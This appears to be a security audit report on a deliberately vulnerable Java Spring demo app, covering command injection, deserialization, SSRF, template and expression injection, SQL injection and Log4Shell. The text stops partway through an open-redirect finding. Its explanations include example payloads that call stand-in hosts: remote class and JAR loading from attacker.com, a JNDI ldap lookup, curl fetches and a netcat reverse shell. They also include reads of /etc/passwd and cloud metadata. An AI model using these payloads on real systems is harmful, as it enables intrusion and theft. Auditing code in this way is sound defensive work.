
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Java RMI registry exposed to remote deserialization attacks
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-306 (Missing Authentication)
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application starts an RMI registry on the default port 1099 with no authentication, transport-level protection (no SSL/TLS socket factory is configured), or access restriction. Any client that can reach port 1099 can send arbitrary serialized Java objects to the RMI registry and to the exported remote object during method invocation. The RMI runtime deserializes these streams on the server; if any gadget-chain library is present on the server classpath (e.g., Commons-Collections, Commons-Beanutils, Groovy — extremely common in Java applications), an attacker can achieve unauthenticated remote code execution using well-known public exploits (e.g., ysoserial `RMIRegistryExploit` / `JRMPClient` payloads). Even without gadgets, the unauthenticated registry allows remote object enumeration and serves as a foothold for JRMP-based attacks. Impact: full server compromise, since the endpoint is bound on all interfaces with zero access control.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via user-controlled `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:25-31`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a string that is passed to `sh -c`. Because the command runs through a shell, an attacker can append arbitrary shell metacharacters, e.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd` or `filepath=$(curl http://evil.sh)`. The command output is returned in the HTTP response, giving the attacker direct remote code execution and command output disclosure on the server (full compromise of the host with the privileges of the application).

### [CRITICAL] OS Command Injection via attacker-controlled `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:40-48`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The HTTP `Host` header is fully attacker-controlled and is concatenated into a shell command executed via `sh -c`. An attacker sends a request to `/codeinject/host` with header `Host: hacked by joychou;cat /etc/passwd` (or any header value containing shell metacharacters such as `;`, `|`, `` ` ``, `$()`), causing arbitrary command execution. The command output is returned to the attacker, resulting in unauthenticated remote code execution.

## src/main/java/org/joychou/controller/Cors.java



## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java native deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/vuln` endpoint deserializes an arbitrary base64-encoded object supplied by the attacker via the `rememberMe` cookie using a plain `ObjectInputStream` with no class filtering. An attacker can generate a gadget-chain payload (e.g., ysoserial `CommonsCollections5`, as the code comments themselves demonstrate) and send it in the cookie. During `readObject()` the gadget chain executes, resulting in unauthenticated remote code execution on the server. The class comment explicitly documents this as a RCE endpoint.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` on user input
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `/deserialize/jackson` endpoint passes an attacker-controlled `payload` parameter directly to Jackson with `enableDefaultTyping()` enabled and target type `Object.class`. This allows the attacker to specify arbitrary classes via `["com.x.ClassName", {...}]` JSON, instantiating them and invoking setters with attacker-controlled values. Known gadget chains (e.g., `JndiRealmFactory` reaching JNDI `ldap://` lookups, as noted in the comment on line 87) enable remote code execution. `enableDefaultTyping` is deprecated precisely because it is unsafe; a whitelist-based `activateDefaultTyping(..., PolymorphicTypeValidator)` or no polymorphic typing should be used.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-694
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint `/deserialize/rememberMe/security` still deserializes fully attacker-controlled data, relying only on a denylist (`AntObjectInputStream`) to block known gadget classes. Denylist filtering cannot enumerate all dangerous classes — any gadget chain built from classes not on the list (different library versions, other gadget sources like `CommonsBeanutils`, `Groovy`, `Spring`-internal classes, etc.) still deserializes and executes. Deserialization of untrusted input should be avoided entirely or protected with a strict allowlist/`ObjectInputFilter`; the denylist provides only partial protection, leaving the endpoint exploitable for RCE with non-blocklisted gadgets.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of user-controlled input leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    ...
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
```
- **Explanation**: The endpoint `/fastjson/deserialize` passes raw, attacker-controlled POST body directly to `JSON.parseObject()` without enabling any safe-mode restrictions or validating input. On fastjson versions with autotype enabled (≤ 1.2.24, or later versions where autotype is re-enabled or bypassable via crafted `@type` values), an attacker can submit a JSON payload with a `@type` key referencing a gadget class (e.g., `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` with `_bytecodes`, or `JdbcRowSetImpl` for JNDI injection). Fastjson will instantiate the class and invoke setters/getters, resulting in arbitrary code execution or remote class loading on the server. The developer's own `main()` method at line 32–33 demonstrates exactly this gadget (`TemplatesImpl` bytecode payload executed via `Feature.SupportNonPublicField`), confirming the application is intentionally built against a fastjson version that supports autotype deserialization. Impact is full server compromise (RCE). Additionally, line 26 returns the raw exception (`e.toString()`) to the client, leaking stack/classpath details that help an attacker fingerprint the fastjson version and refine the exploit gadget chain.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal — arbitrary file write via `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The endpoint `/file/upload` performs **no validation at all** on the uploaded file. The client-supplied `originalFilename` is concatenated directly to `/tmp/` and used as the write destination. An attacker can submit a multipart filename such as `../../../../etc/cron.d/pwn` or `../../webapps/ROOT/shell.jsp` to write attacker-controlled bytes to an arbitrary location on the filesystem. Because the file content is fully attacker-controlled (no suffix, MIME, or content checks), this can lead to remote code execution (e.g., overwriting cron jobs, SSH keys, or dropping a webshell into a served directory). The endpoint is unauthenticated.

### [HIGH] Path traversal in "picture-only" upload bypasses the upload directory
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92` (used at line 144)
- **CWE**: CWE-22
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
...
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although `/file/upload/picture` validates the extension (`.jpg`, `.png`, ...), the MIME type, and that the content is a real image, the filename is still concatenated into the destination path without normalization. An attacker can upload a genuine (polyglot-safe) image with a filename like `../../../var/www/html/img/../../etc/whatever.jpg` and have it written outside `/tmp/`. Writing image content to arbitrary paths still enables attacks such as overwriting configuration/cache files or planting content in predictable locations; combined with the traversal it defeats the intended containment of the upload folder.

### [HIGH] Arbitrary file deletion via attacker-controlled path passed to `deleteFile()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107` (also lines 125, 136, 148)
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
- **Explanation**: When any of the validation checks fail, the code calls `deleteFile(filePath)` where `filePath = "/tmp/" + multifile.getOriginalFilename()` is fully attacker-controlled and never normalized. By sending a request with filename `../../../home/app/application.properties` (or any target file) and an illegal suffix, the attacker triggers `new File("/tmp/../../../home/app/application.properties").delete()` — deleting arbitrary files readable by the application user. This can cause denial of service or destroy critical configuration/lock/database files. Note also that the check at line 159 (`isFile() && exists()`) does not prevent deletion outside the upload directory.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT authentication cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The cookie carrying the JWT authentication token is created without calling `cookie.setHttpOnly(true)`. As a result, the token is readable by client-side JavaScript, so any XSS vulnerability elsewhere in the application (or an injected script via a compromised dependency) allows an attacker to steal the JWT via `document.cookie` and replay it for up to 24 hours (`setMaxAge(86400)`) to impersonate the victim. Setting the `HttpOnly` attribute would mitigate token theft through XSS.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — Remote Code Execution via Log4j JNDI lookup injection
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled request parameter `token` is passed unsanitized into the Log4j 2 logger. If a vulnerable Log4j 2 version (< 2.15.0, and message lookup is not disabled) is on the classpath, any user can send a request such as `GET /log4j?token=${jndi:ldap://attacker.com/exploit}`. Log4j performs the JNDI lookup during message formatting, fetching and instantiating a remote class from the attacker-controlled LDAP/RMI server, resulting in unauthenticated pre-auth remote code execution (CVE-2021-44228 / CVE-2021-45046) on the application server. The comment in the code itself ("Fix: Update log4j to lastet version") confirms the vulnerable dependency is intentionally present. Impact is full server compromise.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal — Arbitrary File Read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    }
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(imgFile)` / `Files.readAllBytes()` with no validation or canonicalization. An attacker can supply relative traversal sequences such as `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (as the code's own comment demonstrates) or absolute paths like `/etc/shadow`, and the file's contents are returned base64-encoded in the HTTP response. This allows unauthenticated arbitrary file read on the server, exposing source code, configuration files, credentials (e.g., `application.properties`, private keys), and potentially leading to full server compromise.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via unsandboxed QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` with no sandboxing — `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` is never called for this endpoint. QLExpress is a full scripting/expression language with unrestricted access to the JVM, so any unauthenticated attacker who can reach the endpoint achieves remote code execution. As the in-code comment itself demonstrates, an attacker can send a body such as:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```
to load and instantiate an attacker-controlled class from a remote URL, or invoke `Runtime.getRuntime().exec("...")` to execute arbitrary OS commands. Impact is full server compromise (RCE), typically leading to data theft, lateral movement, or full system takeover. The `/sec` endpoint in the same file shows the intended mitigation (global forbid mode plus a method whitelist); `/vuln1` deliberately omits it, leaving the endpoint exploitable.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec` with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is bound directly by Spring MVC from user input (e.g., `GET /rce/runtime/exec?cmd=...`) and passed unmodified to `Runtime.exec()`. An unauthenticated attacker can execute arbitrary operating system commands on the server (e.g., `?cmd=id` or `?cmd=/bin/sh -c <payload>`), leading to full server compromise, data exfiltration, and lateral movement. The command output is even returned in the HTTP response, giving the attacker direct read access.

### [CRITICAL] OS Command Injection via `ProcessBuilder` with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is executed through `/bin/sh -c`, so shell metacharacters are fully interpreted. An unauthenticated attacker can send `GET /rce/ProcessBuilder?cmd=cat+/etc/passwd` or any arbitrary command (including pipes and redirections) and have it executed on the host with the privileges of the application. The command output is returned to the attacker in the response body.

### [CRITICAL] Remote Code Execution via Nashorn `load()` of attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94 (also CWE-917 expression-language/script injection)
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is interpolated into a JavaScript snippet that is evaluated by the Nashorn script engine. Nashorn's `load()` can fetch and execute a remote script, and Nashorn scripts have full access to Java classes (`java.lang.Runtime`, etc.). An attacker hosts a malicious `.js` file (as shown in the code comment: `java.lang.Runtime.getRuntime().exec(...)`) and requests `GET /rce/jscmd?jsurl=http://attacker.com/payload.js`, achieving arbitrary remote code execution on the server. The URL is also not validated, so the endpoint additionally acts as an SSRF primitive.

### [CRITICAL] Unsafe SnakeYAML deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` without a safe constructor allows instantiation of arbitrary Java classes from YAML tags. An unauthenticated attacker sends a payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` to `GET /rce/vuln/yarm?content=...`, causing the server to load a remote JAR and execute attacker code (the classic SnakeYAML deserialization RCE). The sibling `/sec/yarm` endpoint using `SafeConstructor` shows the correct mitigation exists but is not applied here.

### [CRITICAL] Arbitrary Groovy code execution from user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` request parameter is passed directly to `GroovyShell.evaluate()`, which executes arbitrary Groovy/Java code with full access to the JVM and OS. An unauthenticated attacker sends `GET /rce/groovy?content="id".execute().text` (or any payload such as reverse shell, file read/write) to achieve complete remote code execution on the application server.

### [HIGH] Dangerous RCE endpoints exposed without authentication or authorization
- **File**: `src/main/java/org/joychou/controller/Rce.java:27-30`
- **CWE**: CWE-306 / CWE-862
- **Evidence**:
```java
@RestController
@RequestMapping("/rce")
public class Rce {

    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
```
- **Explanation**: No authentication, authorization, or role-based access control is applied to the `/rce` controller or any of its endpoints. Any unauthenticated network client who can reach the application can invoke the command-execution, script-engine, YAML-deserialization, and Groovy endpoints above. Even if these endpoints were intended as test/vuln-demo code, deploying them without access restriction (IP allowlisting, security manager, or removal in production) makes every RCE trivially exploitable by anyone who can reach the service.

## src/main/java/org/joychou/controller/SQLI.java

### [HIGH] SQL Injection in JDBC Statement endpoint
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64-67`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed via `Statement`. An attacker can send `?username=' or '1'='1` to bypass the WHERE clause and dump all user rows (including password columns, which are echoed back in the response), or use UNION/error-based payloads to extract arbitrary data from the database. No authentication is shown on the endpoint, so it is exploitable by any remote caller.

### [HIGH] SQL Injection despite use of PreparedStatement (string concatenation into prepared SQL)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: The user input is concatenated into the SQL string *before* the `PreparedStatement` is created, so no parameterization occurs. The prepared statement provides no protection here. Payloads such as `?username=joychou' or 'a'='a` return all users, and UNION-based or stacked payloads can exfiltrate or modify arbitrary data.

### [HIGH] MyBatis SQL Injection via `${}` interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:181-184`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The mapper method `findByUserNameVuln01` interpolates the raw request parameter into the SQL (documented in the comment as producing `select * from users where username = 'joychou' or '1'='1'`, i.e., MyBatis `${}` usage). An attacker controls the SQL context and can bypass the filter or inject UNION/stacked queries to read or tamper with database contents; results (including password fields) are returned directly in the HTTP response.

### [HIGH] MyBatis SQL Injection via `${}` interpolation in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:191-194`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The mapper builds `select * from users where username like '%${username}%'`-style SQL (per the in-code comment: `... like '%joychou' or '1'='1%'`). The attacker-supplied `username` breaks out of the string literal, allowing boolean-based injection (`?username=x' or '1'='1`) and UNION-based exfiltration of the `users` table (usernames and passwords are returned to the client).

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:201-204`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into the `ORDER BY` clause (`order by ${sort}`), where bind parameters are not possible, so it is concatenated raw. An attacker can inject arbitrary SQL after `ORDER BY` (e.g., `?sort=id desc--` as shown in the comment, or `(select sleep(5))` for time-based blind injection, or `id, (select ...)` for extraction). This allows blind or error-based exfiltration of arbitrary database data.

### [MEDIUM] Sensitive data exposure: password values returned in API responses and logged
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70-74`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
- **Explanation**: The endpoints select `* from users` and return each user's `password` column value directly in the HTTP response, and also write usernames/passwords to application logs (`logger.info(info)`). Even without SQL injection, any caller of these endpoints obtains credential material for all matching accounts, and credentials persisted in logs create further exposure to anyone with log access.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) with arbitrary file read via `URLConnection`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The user-supplied `url` parameter is passed directly to `HttpUtils.URLConnection` with no protocol or host validation. As documented in the comment, the underlying `URLConnection` supports `file`, `ftp`, `jar`, `netdoc` in addition to `http/https`. An attacker can request `?url=file:///etc/passwd` to read arbitrary files from the server, or `?url=http://169.254.169.254/latest/meta-data/` to reach cloud metadata services and internal-only hosts. The response body is returned to the attacker, making this a full-read SSRF.

### [CRITICAL] SSRF and arbitrary local file read via `URL.openStream()`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
int length;
byte[] bytes = new byte[1024];
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: The `url` request parameter is used to construct a `java.net.URL` and `openStream()` is called with no validation whatsoever. `file:///etc/passwd`, `file:///C:/Windows/win.ini`, `jar:file:/...`, or internal `http://` URLs are all fetchable, and the content is streamed back to the attacker in the HTTP response, giving a direct arbitrary-file-read / internal-network-scanning primitive.

### [HIGH] SSRF via Apache HttpAsyncClient endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled `url` is fetched server-side with no `SecurityUtil` check, no protocol whitelist, and redirects are followed by default. An attacker can probe and read from internal services (e.g., Redis, Elasticsearch, cloud metadata endpoints) and receive the response body.

### [HIGH] SSRF via Hutool `HttpUtil.get`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` performs a server-side HTTP request to a fully attacker-controlled URL with no SSRF checks. Although redirects are not followed, the attacker can still directly target internal hosts/ports (e.g., `http://127.0.0.1:6379/`) and read response bodies, enabling internal service interaction and cloud metadata theft.

### [HIGH] SSRF via RestTemplate without URL validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: No `SecurityUtil` check is applied before `httpService.RequestHttp(url, ...)`, and per the sibling endpoint's comment, `RequestHttp` follows redirects. An attacker can reach internal network resources and read the responses; even the redirect-banning variant `/restTemplate/vuln1` (line 277-282) performs no URL/host validation, so direct requests to internal IPs are possible.

### [MEDIUM] DNS rebinding bypass of SSRF check (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 (also CWE-367 TOCTOU)
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The SSRF check resolves the hostname at validation time, then `HttpUtil.get(url)` resolves the same hostname again when performing the request. Because DNS caching is explicitly weakened (TTL set to 0), an attacker controlling a DNS server can return a safe public IP during `checkSSRFWithoutRedirect` and an internal address (e.g., `127.0.0.1`, `169.254.169.254`) during the actual fetch, bypassing the check entirely — a classic check-then-use race.

### [MEDIUM] HTTP response header injection via unsanitized filename in `Content-Disposition`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```java
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename is derived directly from the attacker-controlled `url` parameter without filtering CR/LF or quote characters. A request such as `?url=http://x/a%0d%0aSet-Cookie:admin=1%0d%0a%0d%0a<html>...` allows injecting arbitrary response headers (cookie setting, cache poisoning) and, depending on the servlet container, response body splitting leading to reflected XSS.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution in Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated HTTP GET endpoint `/ssti/velocity` passes the user-supplied `template` request parameter directly into `Velocity.evaluate()`, which renders it as a Velocity template. Velocity templates support arbitrary Java method invocation via reflection, so an attacker can inject template directives such as `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")` to execute arbitrary operating-system commands on the server, resulting in full remote code execution. The exploit is trivially reachable (simple GET request, no authentication or input validation), and the code comment itself acknowledges the flaw. The fix is to never pass user-controlled data as the template itself — only as safe, non-executable context variables.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:25-27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The unauthenticated HTTP parameter `value` is passed directly to `SpelExpressionParser.parseExpression()` and evaluated. Because no evaluation context is supplied, the default `StandardEvaluationContext` is used, which allows type references and method invocation. An attacker sends a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec('curl http://evil/shell')` (or `new java.lang.ProcessBuilder(...)`) to achieve arbitrary command execution / full RCE on the server. The evaluation result is also reflected in the response, making exploitation trivially verifiable.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:36-41`
- **CWE**: CWE-917 / CWE-94
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The attacker-controlled `value` parameter is parsed as a SpEL template with `TemplateParserContext` and evaluated against an explicit `StandardEvaluationContext`, which permits arbitrary type resolution and method calls. An attacker sends `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('nc -e /bin/sh evil.com 4444')}` to execute arbitrary operating-system commands, resulting in unauthenticated remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring view redirect prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly to the Spring `redirect:` view prefix with no validation. A request such as `GET /urlRedirect/redirect?url=https://evil.example.com` makes Spring issue a redirect to the attacker-controlled absolute URL. Attackers abuse this in phishing campaigns that leverage the trusted application's domain (e.g., in email links), bypassing URL-based mail/web filters. Any victim clicking the crafted link is silently redirected to a malicious site.

### [HIGH] Open Redirect via attacker-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `Location` response header is set directly from the unvalidated `url` request parameter. A request like `GET /urlRedirect/setHeader?url=https://evil.example.com` returns a 301 with `Location: https://evil.example.com`, causing browsers to follow the redirect to an arbitrary attacker-controlled destination. Because it is a 301, browsers and intermediaries may cache it, amplifying the phishing impact. Additionally, header values containing CR/LF could attempt header injection depending on container hardening, but the open redirect itself is directly exploitable.

### [HIGH] Open Redirect via unvalidated `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
